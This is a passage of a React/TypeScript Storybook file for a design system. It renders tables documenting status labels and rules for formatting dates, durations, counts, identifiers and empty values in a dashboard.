  const renderStatus = ({ row }: TableCellContext<StatusWord, unknown>) =>
    row.original.icon
      ? attention(row.original.label, row.original.color)
      : status(row.original.label, row.original.color);

  const renderMeaning = ({ row }: TableCellContext<StatusWord, unknown>) => (
    <Text size='sm' truncate>
      {row.original.meaning}
    </Text>
  );

  const renderReplaces = ({ row }: TableCellContext<StatusWord, unknown>) =>
    row.original.replaces ? (
      <Text size='sm' color='secondary' truncate>
        {row.original.replaces}
      </Text>
    ) : (
      EMPTY
    );

  const columns: TableColumnDef<StatusWord>[] = [
    {
      accessorKey: 'label',
      header: 'Status',
      size: 160,
      minSize: 160,
      maxSize: 160,
      enableSorting: false,
      cell: renderStatus,
    },
    {
      accessorKey: 'meaning',
      header: 'Means',
      size: 520,
      minSize: 320,
      maxSize: 640,
      enableSorting: false,
      cell: renderMeaning,
    },
    {
      accessorKey: 'replaces',
      header: 'Use it in place of',
      size: 320,
      minSize: 200,
      maxSize: 420,
      enableSorting: false,
      cell: renderReplaces,
    },
  ];

  return (
    <Page name='statuses' fullSize fixedHeight data-testid='statuses-page'>
      <PageContent>
        <Table
          aria-label='Status vocabulary'
          data={STATUS_WORDS}
          columns={columns}
          getRowId={getId}
          data-testid='statuses-table'
        />
      </PageContent>
    </Page>
  );
};

interface FormatRule {
  id: string;
  question: string;
  example: ReactNode;
  rule: string;
}

const FORMAT_RULES: FormatRule[] = [
  {
    id: 'recency',
    question: 'How long ago?',
    example: <FormatDateTime value='2026-11-22T10:00:00' />,
    rule: 'Last seen, Updated, Last active. Relative; the exact moment is in the tooltip.',
  },
  {
    id: 'moment',
    question: 'At what exact moment?',
    example: <FormatDateTime value='2026-12-14T10:31:39' format='datetime' layout='inline' />,
    rule: 'Attacks, logs, change history. Date and time on one line.',
  },
  {
    id: 'day',
    question: 'What day?',
    example: <FormatDateTime value='2027-03-01T00:00:00' format='date' />,
    rule: 'Created, Expires. A future date is never relative.',
  },
  {
    id: 'duration',
    question: 'How long did it take?',
    example: <FormatDuration value={136_000} />,
    rule: 'The two largest units.',
  },
  {
    id: 'count',
    question: 'How many, roughly?',
    example: <FormatNumber value={59_614} />,
    rule: 'Whole to 999, short from 1,000. The exact figure is in the tooltip.',
  },
  {
    id: 'exact',
    question: 'How many, exactly?',
    example: partOfWhole(2475, 2475),
    rule: 'Limits, billing, a part of a whole: every digit, with separators.',
  },
  {
    id: 'label',
    question: 'A number that is a name',
    example: <Code size='m'>8443</Code>,
    rule: 'An ID, a port, a year or a response code is never shortened or right-aligned.',
  },
  {
    id: 'empty',
    question: 'No value, not applicable',
    example: EMPTY,
    rule: 'One em dash in secondary text. Never "N/A", "None" or "Unknown".',
  },
  {
    id: 'absence',
    question: 'Absence is the answer',
    example: muted('Never'),
    rule: 'A muted word: "Never", "None", "No".',
  },
  {
    id: 'zero',
    question: 'Zero',
    example: <FormatNumber value={0} />,
    rule: 'Zero is a value. It is written as 0, never as a dash.',
  },
];

/** Which format answers which question: dates, numbers and the three kinds of nothing. */
export const Formats: StoryFn = () => {
  const renderQuestion = ({ row }: TableCellContext<FormatRule, unknown>) => (
    <Text size='sm' truncate>
      {row.original.question}
    </Text>
  );

  const renderExample = ({ row }: TableCellContext<FormatRule, unknown>) => row.original.example;

  const renderRule = ({ row }: TableCellContext<FormatRule, unknown>) => (
    <Text size='sm' color='secondary' truncate>
      {row.original.rule}
    </Text>
  );

  const columns: TableColumnDef<FormatRule>[] = [
    {
      accessorKey: 'question',
      header: 'The column answers',
      size: 240,
      minSize: 200,
      maxSize: 320,
      enableSorting: false,
      cell: renderQuestion,
    },
    {
      id: 'example',
      header: 'Cell',
      size: 220,
      minSize: 180,
      maxSize: 280,
      enableSorting: false,
      cell: renderExample,
    },
    {
      accessorKey: 'rule',
      header: 'Rule',
      size: 520,
      minSize: 320,
      maxSize: 640,
      enableSorting: false,
      cell: renderRule,
    },
  ];

  return (
    <Page name='formats' fullSize fixedHeight data-testid='formats-page'>
      <PageContent>
        <Table
          aria-label='Formats'
          data={FORMAT_RULES}
          columns={columns}
          getRowId={getId}
          data-testid='formats-table'
        />
      </PageContent>
    </Page>
  );
};
